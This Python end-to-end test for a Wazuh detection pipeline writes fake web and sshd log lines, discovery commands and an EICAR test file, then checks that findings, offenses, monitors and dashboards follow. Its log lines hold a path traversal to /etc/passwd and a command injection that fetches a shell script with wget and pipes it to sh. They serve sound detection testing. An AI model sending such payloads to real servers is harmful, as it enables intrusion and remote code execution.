#!/usr/bin/env python3
"""End to end on the live stack: harmless traces on this host -> event -> finding -> offense -> monitor -> dashboard.

  python3 -B tests/e2e.py          on the docker host in ~/wazuh5, as a user with sudo; about 5 minutes, exit 1 if a link fails
  python3 -B tests/e2e.py clean    removes the web files of earlier runs (the quarantine is left alone)

Not part of `content.py test`: that replays log lines, this needs the agent (5.0, whodata), detectors, worker,
monitors and the quarantine script. Not in the first minute after an agent start: a file written while the agent
still scans is only seen by its next scan, 12 h later (measured 2026-12-29). Every run has a new address of 203.0.113.0/24 (documentation net) and a new
user wzt<time>, so the "once a day" limits of the worker do not hide a second run. Nobody logs in and nothing is
attacked: web and sshd lines are only written to logs. It raises real alerts, an offense among them.
"""
import json, os, random, subprocess, sys, time
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import dashboards
from content import api

WAIT = 480      # s; detectors run every minute, the worker every minute, FIM and the quarantine take up to 90 s
MARK = time.strftime("%H%M%S", time.gmtime())
IP, USER, WEB = f"203.0.113.{random.randint(100, 250)}", f"wzt{MARK}", Path("/var/www")
SCRIPT, EICAR = WEB / f"wztest-e2e-{MARK}.php", WEB / f"wztest-e2e-{MARK}.eicar"
T0 = time.time()
FINDINGS, ALERTS = "wazuh-findings-v5-*", "/_plugins/_alerting/monitors/alerts?size=100&sortString=start_time&sortOrder=desc"


def sudo(*cmd, text=None):
    subprocess.run(["sudo", *cmd], input=text, text=True, check=True, stdout=subprocess.DEVNULL)


def web(path):
    day = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    # a file the agent reads as syslog, so the log of the real web server stays clean
    sudo("tee", "-a", "/var/ossec/logs/active-responses.log", text=f'{IP} - - [{day}] "GET {path} HTTP/1.1" 200 512 "-" "wztest-e2e"\n')


def sshd(line):
    sudo("logger", "-t", "sshd", "--id=4242", line)


def scenario():
    web("/index.php?f=../../../../etc/passwd")
    web(f"/x?c=;wget+http://{IP}/a.sh|sh")
    for i in range(9):
        sshd(f"Failed password for {USER} from {IP} port {40000 + i} ssh2")
    time.sleep(3)
    sshd(f"Accepted password for {USER} from {IP} port 50001 ssh2")
    for cmd in (["whoami"], ["hostname"], ["ip", "-br", "link"], ["ss", "-tln"], ["whoami"], ["base64", "--version"]):
        subprocess.run(cmd, stdout=subprocess.DEVNULL, check=True)
    # moved, not written in place: FIM hashes the finished file (a slow write is hashed while still empty)
    for target, text in ((SCRIPT, f"<?php // wztest-e2e {MARK}, no code\n"),
                         (EICAR, "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE" + "!$H+H*")):
        part = Path.home() / f".{target.name}"
        part.write_text(text)
        sudo("mv", str(part), str(target))


def count(index, *filters, since=T0):
    return api("POST", f"/{index}/_count", {"query": {"bool": {"filter": [
        {"range": {"@timestamp": {"gte": int(since * 1000), "format": "epoch_millis"}}}, *filters]}}})["count"]


ip, user = {"term": {"source.ip": IP}}, {"term": {"user.name": USER}}
rule = lambda *ids: {"terms": {"wazuh.rule.tags": [f"wazuh4.r{i}" for i in ids]}}
path = lambda p: {"term": {"file.path": str(p)}}
me = {"term": {"user.effective.name": os.environ.get("USER", "")}}


def alert(monitor):
    """The monitor has an open alert from this run. A query monitor keeps one alert for as long as it is true, maybe
    since an earlier run: there its own query has to find this run's traces as well."""
    if not any(a["monitor_name"] == monitor and max(a["start_time"], a.get("last_notification_time") or 0) >= T0 * 1000
               and a["state"] == "ACTIVE" for a in api("GET", ALERTS)["alerts"]):
        return False
    hits = api("POST", "/_plugins/_alerting/monitors/_search", {"size": 500, "query": {"match_all": {}}})["hits"]["hits"]
    spec = next(m for h in hits if (m := h["_source"].get("monitor") or h["_source"]).get("name") == monitor)
    if spec["monitor_type"] != "query_level_monitor":
        return True
    found = json.dumps(api("POST", "/_plugins/_alerting/monitors/_execute?dryrun=true", spec)["input_results"])
    return any(x in found for x in (IP, USER, SCRIPT.name, EICAR.name))


def panels(board, what):
    """Panels of a board (as in dashboards/, the loaded board has to exist too) whose own query finds the trace."""
    objs = dashboards.files()[board]
    page = next(o for o in objs if o["type"] == "dashboard")
    dashboards.osd("GET", f"/api/saved_objects/dashboard/{page['id']}")
    n = 0
    for o in objs:
        if o["type"] in ("search", "visualization") and o["references"]:
            index, timed = dashboards.PATTERNS[dashboards.used_fields(o)[0]]
            q = json.loads(o["attributes"]["kibanaSavedObjectMeta"]["searchSourceJSON"])["query"]["query"]
            n += bool(timed) and count(index, {"query_string": {"query": q or "*", "analyze_wildcard": True}}, what) > 0
    return n


def quarantined():
    if EICAR.exists():      # asked every 5 s: sudo, a finding each time, only when it is gone
        return False
    return EICAR.name in subprocess.run(["sudo", "ls", "/var/ossec/quarantine"], capture_output=True, text=True).stdout


CHECKS = {   # in the order of the chain
    "event    web request": lambda: count("wazuh-events-v5-applications", ip),
    "event    sshd login": lambda: count("wazuh-events-v5-system-activity", ip, user),
    "event    file in the web directory": lambda: count("wazuh-events-v5-system-activity", path(SCRIPT), {"term": {"event.dataset": "wazuh.fim"}}),
    "finding  119986 file read in URL": lambda: count(FINDINGS, rule(119986), ip),
    "finding  119981 command in URL": lambda: count(FINDINGS, rule(119981), ip),
    "finding  119930 script in the web directory": lambda: count(FINDINGS, rule(119930), path(SCRIPT)),
    "finding  119959 discovery command": lambda: count(FINDINGS, rule(119959), me),
    "finding  119940 malicious hash": lambda: count(FINDINGS, rule(119940), path(EICAR)),
    "response file moved to the quarantine": quarantined,
    "finding  119941 quarantine report": lambda: count(FINDINGS, rule(119941), path(EICAR)),
    "worker   119910 login after brute force": lambda: count(FINDINGS, rule(119910), ip),
    "worker   119913 login after web attack": lambda: count(FINDINGS, rule(119913), ip),
    "worker   119914 login of an attacker": lambda: count(FINDINGS, rule(119914), ip),
    "worker   119960 discovery burst": lambda: count(FINDINGS, rule(119960), {"term": {"user.name": os.environ.get("USER", "")}}),
    # run over ssh: 119978 fails if the agent sends no login record of auditd, or the event keeps no raw record
    "worker   119978 command with the address of its session": lambda: count(FINDINGS, rule(119978), {"term": {"process.executable": "/usr/bin/base64"}}),
    "worker   119979 file with the address of the user": lambda: count(FINDINGS, rule(119979), path(SCRIPT)),
    "offense  of the address": lambda: count(FINDINGS, rule(119901, 119902, 119903), ip),
    "monitor  wazuh-critical-alerts": lambda: alert("wazuh-critical-alerts"),
    "monitor  wazuh-offenses": lambda: alert("wazuh-offenses"),
    "monitor  wazuh-quarantine": lambda: alert("wazuh-quarantine"),
    "board    soc shows the address": lambda: panels("soc", ip),
    "board    triage shows the address": lambda: panels("triage", ip),
    "board    web shows the address": lambda: panels("web", ip),
    "board    authentication shows the login": lambda: panels("authentication", ip),
    "board    fim shows the script": lambda: panels("fim", path(SCRIPT)),
}


def main():
    print(f"{datetime.now(timezone.utc):%F %T} UTC: address {IP}, user {USER}, files {SCRIPT}, {EICAR}", flush=True)
    scenario()
    todo = dict(CHECKS)
    while todo and time.time() - T0 < WAIT:
        for name, check in list(todo.items()):
            if n := check():
                print(f"ok   {time.time() - T0:4.0f} s  {name}" + (f" ({n})" if n is not True else ""), flush=True)
                del todo[name]
        time.sleep(5)
    for name in todo:
        print(f"FAIL {WAIT:4} s  {name}")
    print(f"{len(CHECKS) - len(todo)} of {len(CHECKS)} links ok. Left behind: {SCRIPT}, the quarantined file, alerts of {IP} and {USER}")
    return 1 if todo else 0


if __name__ == "__main__":
    if sys.argv[1:] == ["clean"]:
        for f in WEB.glob("wztest-e2e-*"):
            sudo("rm", str(f))
            print(f"removed {f}")
    elif sys.argv[1:]:
        sys.exit(__doc__)
    else:
        sys.exit(main())
